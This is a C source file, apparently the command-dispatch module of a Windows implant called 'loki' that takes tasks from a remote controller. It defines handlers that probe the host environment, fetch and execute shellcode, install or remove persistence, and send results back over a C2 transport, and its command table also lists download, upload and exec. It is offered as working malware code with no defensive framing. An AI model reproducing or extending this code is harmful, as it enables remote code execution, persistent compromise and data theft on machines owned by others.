#include "loki/command.h"

#include "loki/persist.h"
#include "loki/probe.h"
#include "loki/protocol.h"
#include "loki/shellcode.h"
#include "loki_config.h"

#include <windows.h>

#include <string.h>

typedef bool (*loki_command_function)(loki_transport *,
                                       const uint8_t *,
                                       const loki_task *,
                                       uint8_t *,
                                       size_t,
                                       uint8_t *,
                                       size_t);

typedef struct loki_command_spec {
    loki_command_id id;
    const char *name;
    loki_command_function execute;
} loki_command_spec;

static const loki_command_spec g_commands[] = {
    {LOKI_COMMAND_ENVIRONMENT_PROBE, "environment_probe", loki_command_probe},
    {LOKI_COMMAND_DOWNLOAD, "download", loki_command_download},
    {LOKI_COMMAND_UPLOAD, "upload", loki_command_upload},
    {LOKI_COMMAND_SHELLCODE_EXECUTE, "shellcode_execute", loki_command_shellcode},
    {LOKI_COMMAND_PERSIST, "persist", loki_command_persist},
    {LOKI_COMMAND_EXEC, "exec", loki_command_exec}
};

static bool parse_one_byte_ack(const uint8_t *frame_data,
                               size_t frame_length,
                               loki_message_kind expected_kind)
{
    loki_frame_view frame;
    loki_reader reader;
    uint8_t status = 0U;
    if (!loki_frame_decode(frame_data, frame_length, &frame) ||
        frame.kind != expected_kind) {
        return false;
    }
    loki_reader_init(&reader, frame.body, frame.body_length);
    return loki_read_u8(&reader, &status) && status == 1U &&
           loki_reader_done(&reader);
}

bool loki_command_send_result(loki_transport *transport,
                               const uint8_t callback_uuid[LOKI_UUID_SIZE],
                               const loki_task *task,
                               bool success,
                               uint64_t size,
                               const uint8_t digest[LOKI_SHA256_SIZE],
                               uint32_t error_code,
                               const char *label,
                               uint8_t *frame,
                               size_t frame_capacity,
                               uint8_t *response,
                               size_t response_capacity)
{
    uint8_t body[LOKI_UUID_SIZE + 2U + 8U + LOKI_SHA256_SIZE + 4U + 1U +
                 LOKI_FILENAME_CAPACITY];
    uint8_t zero_digest[LOKI_SHA256_SIZE] = {0U};
    const uint8_t *selected_digest = (success && digest != NULL) ? digest : zero_digest;
    size_t label_length = label == NULL ? 0U : strlen(label);
    loki_writer writer;
    size_t frame_length = 0U;
    size_t response_length = 0U;
    bool encoded;

    if (transport == NULL || callback_uuid == NULL || task == NULL ||
        frame == NULL || response == NULL || label_length > UINT8_MAX) {
        return false;
    }
    loki_writer_init(&writer, body, sizeof(body));
    encoded = loki_write_bytes(&writer, task->uuid, LOKI_UUID_SIZE) &&
              loki_write_u8(&writer, (uint8_t)task->command) &&
              loki_write_u8(&writer, success ? (uint8_t)0U : (uint8_t)1U) &&
              loki_write_u64(&writer, size) &&
              loki_write_bytes(&writer, selected_digest, LOKI_SHA256_SIZE) &&
              loki_write_u32(&writer, error_code) &&
              loki_write_text8(&writer, label, label_length) &&
              loki_frame_encode(LOKI_COMMAND_RESULT_REQUEST,
                                 body, writer.length, frame, frame_capacity,
                                 &frame_length) &&
              loki_transport_exchange(transport, callback_uuid,
                                       frame, frame_length, response,
                                       response_capacity, &response_length) &&
              parse_one_byte_ack(response, response_length,
                                 LOKI_COMMAND_RESULT_ACK);
    SecureZeroMemory(zero_digest, sizeof(zero_digest));
    SecureZeroMemory(body, sizeof(body));
    return encoded;
}

static bool build_probe_response(const uint8_t task_uuid[LOKI_UUID_SIZE],
                                 const loki_probe_result *probe,
                                 uint8_t *frame,
                                 size_t frame_capacity,
                                 size_t *frame_length)
{
    uint8_t result[LOKI_PROBE_RESULT_SIZE];
    uint8_t body[LOKI_UUID_SIZE + 1U + LOKI_PROBE_RESULT_SIZE];
    size_t result_length = 0U;
    loki_writer writer;
    bool success;

    if (!loki_probe_encode(probe, result, sizeof(result), &result_length)) {
        return false;
    }
    loki_writer_init(&writer, body, sizeof(body));
    success = loki_write_bytes(&writer, task_uuid, LOKI_UUID_SIZE) &&
              loki_write_u8(&writer, 0U) &&
              loki_write_bytes(&writer, result, result_length) &&
              loki_frame_encode(LOKI_RESPONSE_REQUEST, body, writer.length,
                                 frame, frame_capacity, frame_length);
    SecureZeroMemory(result, sizeof(result));
    SecureZeroMemory(body, sizeof(body));
    return success;
}

bool loki_command_probe(loki_transport *transport,
                         const uint8_t callback_uuid[LOKI_UUID_SIZE],
                         const loki_task *task,
                         uint8_t *frame,
                         size_t frame_capacity,
                         uint8_t *response,
                         size_t response_capacity)
{
    loki_probe_result probe;
    size_t frame_length = 0U;
    size_t response_length = 0U;
    bool success;

    ZeroMemory(&probe, sizeof(probe));
    loki_probe_collect(&probe);
    success = build_probe_response(task->uuid, &probe, frame, frame_capacity,
                                   &frame_length) &&
              loki_transport_exchange(transport, callback_uuid,
                                       frame, frame_length, response,
                                       response_capacity, &response_length) &&
              parse_one_byte_ack(response, response_length, LOKI_RESPONSE_ACK);
    SecureZeroMemory(&probe, sizeof(probe));
    return success;
}

bool loki_command_shellcode(loki_transport *transport,
                             const uint8_t callback_uuid[LOKI_UUID_SIZE],
                             const loki_task *task,
                             uint8_t *frame,
                             size_t frame_capacity,
                             uint8_t *response,
                             size_t response_capacity)
{
    uint8_t digest[LOKI_SHA256_SIZE] = {0U};
    uint32_t exit_code = 0U;
    uint32_t error_code = 0U;
    bool ran;

    ran = loki_shellcode_fetch_and_run(transport, callback_uuid, task,
                                        frame, frame_capacity, response,
                                        response_capacity, digest,
                                        &exit_code, &error_code);
    bool sent;
    if (!ran) {
        sent = loki_command_send_result(transport, callback_uuid, task, false,
                                         task->expected_size, digest, error_code,
                                         "shellcode", frame, frame_capacity,
                                         response, response_capacity);
        SecureZeroMemory(digest, sizeof(digest));
        return sent;
    }
    sent = loki_command_send_result(transport, callback_uuid, task, true,
                                     task->expected_size, digest, exit_code,
                                     "shellcode", frame, frame_capacity,
                                     response, response_capacity);
    SecureZeroMemory(digest, sizeof(digest));
    return sent;
}

bool loki_command_persist(loki_transport *transport,
                           const uint8_t callback_uuid[LOKI_UUID_SIZE],
                           const loki_task *task,
                           uint8_t *frame,
                           size_t frame_capacity,
                           uint8_t *response,
                           size_t response_capacity)
{
    uint32_t error_code = 0U;
    const char *label = task->persist_action == LOKI_PERSIST_INSTALL ?
                        "install" : "remove";
    bool success = loki_persist_apply(task->persist_action, &error_code);
    bool sent = loki_command_send_result(transport, callback_uuid, task, success,
                                          0U, NULL, error_code, label, frame,
                                          frame_capacity, response,
                                          response_capacity);
    return sent;
}

bool loki_command_dispatch(loki_transport *transport,
                            const uint8_t callback_uuid[LOKI_UUID_SIZE],
                            const loki_task *task,
                            uint8_t *frame,
                            size_t frame_capacity,
                            uint8_t *response,
                            size_t response_capacity)
{
    size_t index;
    if (transport == NULL || callback_uuid == NULL || task == NULL ||
        !task->present) {
        return false;
    }
    for (index = 0U; index < sizeof(g_commands) / sizeof(g_commands[0]); ++index) {
        if (g_commands[index].id == task->command) {
            return g_commands[index].execute(transport, callback_uuid, task,
                                             frame, frame_capacity, response,
                                             response_capacity);
        }
    }
    return false;
}